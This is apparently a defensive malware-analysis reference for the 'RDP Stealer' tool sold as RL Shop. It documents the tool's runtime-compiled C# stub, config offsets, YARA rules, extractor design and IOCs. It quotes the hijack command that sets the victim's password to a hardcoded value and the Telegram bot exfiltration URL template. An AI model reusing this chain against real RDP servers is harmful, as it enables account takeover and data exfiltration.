# RDP Stealer (RL Shop) — family reference

RDP Stealer is a **single-binary RDP-hijack / credential-harvest tool**
sold under the "RL Shop" brand — not a classic browser stealer. The
shipped PE (`RDP Stealer.exe`, 262 656 B) is a two-layer .NET construct:
an outer **VB.NET** WinForms app (net40, `Microsoft.VisualBasic`)
obfuscated with SmartAssembly-style renaming, which **compiles an embedded
C# source stub at runtime** via CodeDom `CompileAssemblyFromSource` and
runs it. The inner stub (namespace `localhost`, methods `rdpgrabber()` /
`selfRemove()`) tests whether the host is an RDP server (TCP
127.0.0.1:3389), **changes the victim user's password to the hardcoded
value `RL-admin2023/add`** via `net user`, and reports to the operator
over the Telegram Bot API. The extractor recovers the config slots
(`Token`/`ID`, plaintext placeholders in this template copy), the
hardcoded victim password, and the branding IOCs.

## 1. Family overview

* **Name / branding:** "RDP Stealer"; exfil message signed
  **`RL Shop @RL_Shop`** — the tool seller; hardcoded replacement
  password `RL-admin2023/add` (2023 vintage, matching the PE timestamp).
* **Behaviour:** RDP-server detection (connect test to
  `127.0.0.1:3389`) → victim password change
  `net user <user> RL-admin2023/add` → Telegram notification;
  non-RDP hosts get the "This Not RDP" message.
* **Architecture:**
  * outer: VB.NET (net40) WinForms, **SmartAssembly-style obfuscation**
    (`#Strings` heap full of `C<digits>` type names, `ProjectData`,
    `CompilerGeneratedAttribute`, uncompressed metadata stream `#-`);
  * inner: C# source stub **compiled at runtime** (CodeDom, in-memory
    assembly, then `Main`), namespace `localhost`, `rdpgrabber()` +
    `selfRemove()`.
* **Exfil:** `https://api.telegram.org/bot{Token}/sendMessage?chat_id={ID}&text=…`;
  public IP via `https://www.ifconfig.me/`.
* **Components:** stub only — single shipped binary, no builder, no
  panel. The `%token%`/`%ID%` placeholders imply a seller-side
  configuration step (§8).
* **Timestamp:** PE compile time 1682878485 = **2023-04-30**, consistent
  with the `RL-admin2023` branding.

Components inventory:

| path | size | sha256 | role |
|---|---|---|---|
| `rdp-stealer-rar/RDP Stealer.exe` | 262 656 | `44d3285bc61dce9e76355aa7854087fc8ac5bedfb37939418cfd75f1fbc04634` | shipped PE: i386 .NET (CLR), 3 sections (.text/.rsrc/.reloc); Win32 .rsrc directory zeroed (anti-triage); no overlay |

The .rsrc PE section exists but its directory root is all-zero bytes
(resource table stripped — deliberate anti-triage, no icon/version info to
mine); managed resources live in .text.

## 2. Kit provenance

Single-binary corpus, delivered in the Ultimate-Stealer-Collection batch
as `rdp-stealer-rar/`. No README, no sale thread, no kit credits beyond
the in-band `RL Shop @RL_Shop` signature. The "RL Shop" branding ties the
tool to a seller storefront identity; nothing else about the author is in
the binary. All KillStealers deliverables were re-derived by fresh static
analysis of the one PE; the config vector was verified byte-exactly on
the real file (placeholder offsets below).

## 3. Technical analysis

### Config storage (byte-verified on the shipped binary)

Location: **managed resource of the outer assembly** — CLR directory
resources rva `0x19108`, size `0xe11d` (file offset `0x17308`), a
`.NET RuntimeResourceSet` named `RDP_Stealer.Resources.resources`
containing the string entry **"Stub"** = the full C# source text of the
inner stealer. Config lives as plain C# declarations inside that source
(verified bytes, real file):

```
file off 0x174af:  public static string Token = "%token%";   // TG bot token slot
file off 0x174d8:  public static string ID    = "%ID%";      // TG chat id slot
file off 0x17503:  public static string pass  = "RL-admin2023/add";  // victim pw (hardcoded)
file off 0x176f5:  message template w/ "====[Rezlt information]====" and "RL Shop @RL_Shop"
file off 0x183ce:  https://api.telegram.org/bot + Token + /sendMessage?chat_id= + ID
```

This shipped copy still contains literal `%token%`/`%ID%` — it is the
**pre-configuration template** (or the outer layer substitutes its own
SA-encrypted values at compile time — unresolved, §8).

### Crypto

**None on the config** — placeholders are plain ASCII and the stub source
is plain text inside the managed resource (verified). The outer layer's
SmartAssembly obfuscation is renaming-level (entry token `0x6000003`,
uncompressed `#-` tables stream); its string-encryption blobs were not
recovered and no crypto claims are asserted beyond renaming. No
packer/overlay; no .NET Reactor / Confuser signatures.

### Behavior chain

1. RDP check: TCP connect to `127.0.0.1:3389`.
2. On RDP host: `net user <victim> RL-admin2023/add` (password hijack —
   the operator can then RDP in with the known password).
3. Telegram report `====[Rezlt information]====` + `RL Shop @RL_Shop`;
   public IP echoed via `https://www.ifconfig.me/`.
4. Non-RDP host: "This Not RDP" message. `selfRemove()` cleanup on the
   inner stub side.

## 4. YARA suite — `rules/rdpstealer_suite.yar`

Two rules, both PE-guarded (`uint16(0) == 0x5A4D`):

| Rule | Weight | Detects what |
|---|---|---|
| `RdpStealer_Suite` | 3 | any of: `RL-admin2023/add` / `@RL_Shop` / `====[Rezlt information]====` |
| `RdpStealer_Suite_Support` | 1 | `2 of them`: `This Not RDP`, `%token%` placeholder (pair with `%ID%`), `rdpgrabber` |

Anchor table (anchor → context → weight):

| anchor | context | weight | exclusive? |
|---|---|---|---|
| `RL-admin2023/add` | hardcoded victim password, stub source @0x17503 | 3 | yes |
| `@RL_Shop` | operator branding in exfil message @0x176f5 | 3 | yes |
| `====[Rezlt information]====` | exfil message header @0x176f5 | 3 | yes |
| `This Not RDP` | negative-detect TG message @0x178bd | 2 | yes |
| `%token%` + `%ID%` | builder placeholder pair in the embedded stub @0x174af | 2 | yes in this corpus (generic builder pattern in the wild) |
| `rdpgrabber` | inner-stub method name | 1 (support) | **no — also in the salsastealer corpus (Salsa `obj/Release/Stealer.pdb`)** |

**Lineage notes.** `rdpgrabber` is a shared token with the salsastealer
corpus (it appears in `Salsa/obj/Release/Stealer.pdb`) — it is therefore
confined to the weight-1 supporting rule and never identifies alone; a
`rdpgrabber` hit with no RL-Shop strings is *lineage* evidence, not this
family. The SmartAssembly `C\d{10}` rename storm in `#Strings` is a
packer-level pattern, likewise never a family gate. The FP matrix records
**no cross-family fires** for this suite: neither RdpStealer rule fires
anywhere outside the family corpus, and no other suite fires on
`RDP Stealer.exe` (only the family's own two rules hit it).

## 5. Extractor — `toolsrc/rdpstealerextractor` (binary: `extractors/RdpStealer`)

```
Usage:   extractors/RDPStealer <sample-path>
Output:  [RDPStealer] progress lines on stdout
         RDPStealer_extractor_output.json in the CWD
         KSEXTRACT:JSONFILE:<path> marker line
Exit:    0 = ran to completion (also for identified:false), 1 = operational failure, 2 = usage
```

Go, stdlib + shared `grabberkit`. Identification gates (all
corpus-unique, ASCII or UTF-16LE): the victim password
`RL-admin2023/add`, `@RL_Shop`, `====[Rezlt information]====`,
`This Not RDP`, or the `%token%`+`%ID%` placeholder pair (supporting
gate). `rdpgrabber` and the SmartAssembly rename storm never gate.

Extraction on a PE: parse PE → CLR header (data dir 14) → managed
resources rva 0x19108 / size 0xe11d → file offset 0x17308 → parse the
COR20 resource blob (`.NET RuntimeResourceSet`) → locate the "Stub" string
entry → regex the C# declarations: `Token = "…"`, `ID = "…"`,
`pass = "…"`. Values that are still `%token%`/`%ID%` mark an
`unconfigured_template`; real values (bot-token shape) mark a configured
build. IOC literals (`ifconfig.me`, `api.telegram.org/bot`) are captured
when present, plus the `net user` password-change behavior note.

JSON output shape (shared grabberkit envelope): `tool, version,
input{path,size,sha256}, family, identified, variant
(unconfigured_template | built), components[], config{fields{tg_bot_token,
tg_chat_id, victim_password}, placeholder_fields[]}, crypto[], iocs{gates[],
other[]}, notes`.

## 6. IOCs

**No live C2 values exist** — the sample is unconfigured (`%token%`,
`%ID%` intact), so no bot token/chat id is present.

| kind | value | source |
|---|---|---|
| victim password (attack artifact) | `RL-admin2023/add` | managed resource "Stub", file off 0x17503 |
| operator branding | `RL Shop @RL_Shop` | message template, off 0x176f5 |
| exfil API | `https://api.telegram.org/bot<token>/sendMessage?chat_id=<id>` | off 0x183ce |
| public-IP echo | `https://www.ifconfig.me/` | stub source |
| RDP check | TCP `127.0.0.1:3389` connect test | stub logic |
| behavior | `net user <user> RL-admin2023/add` (victim password change) | stub source |
| PE compile time | 2023-04-30 (timestamp 1682878485) | PE header |

## 7. Validation record

`work/validations/rdp-stealer.json` — **real-binary validation** on the
shipped PE:

* **Target:** `rdp-stealer-rar/RDP Stealer.exe`; exit 0,
  `identified: true` (via `RL-admin2023/add` + `@RL_Shop` + the
  Rezlt-information header).
* **Config keys:** `tg_bot_token, tg_chat_id, victim_password,
  placeholder_fields` — the COR20 managed resource blob (rva 0x19108,
  57 629 B) parsed per the analysis vector: embedded C# stub source with
  `Token=%token%` / `ID=%ID%` placeholders (variant
  `unconfigured_template`) and the hardcoded victim password
  `RL-admin2023/add` recovered.
* **IOC capture:** `https://www.ifconfig.me/`,
  `https://api.telegram.org/bot` (gates); the `net user` password-change
  behavior note (other).
* **Negative controls:** rahid `og.exe` and the prynt fixture → exit 0,
  `identified: false`.

## 8. Limitations & known gaps

1. **Outer layer unresolved:** whether the SmartAssembly-obfuscated
   VB.NET layer contains its own (SA-encrypted) Telegram token/ID to
   substitute into the stub at compile time — or whether the seller
   patches the resource before shipping — is unknown (would require SA
   string-decryption emulation). All config claims are for the *inner
   stub* resource.
2. **Template-only corpus:** one binary, unconfigured. A configured
   (built) sample with a real token has never been exercised; the
   configured-build path rests on the regex shape, not a real build.
3. **Zeroed .rsrc directory:** deliberate anti-triage — no icon/version
   info exists to mine for extra hunt anchors.
4. **Single-sample family coverage:** one 2023 build; later/different RL
   Shop tools with a changed password literal would still need one of
   `@RL_Shop` / `====[Rezlt information]====` to fire the w3 rule.
5. **Shared-token caution:** `rdpgrabber` also exists in the salsastealer
   corpus — do not use it as a family identifier (support-only by
   design, §4).
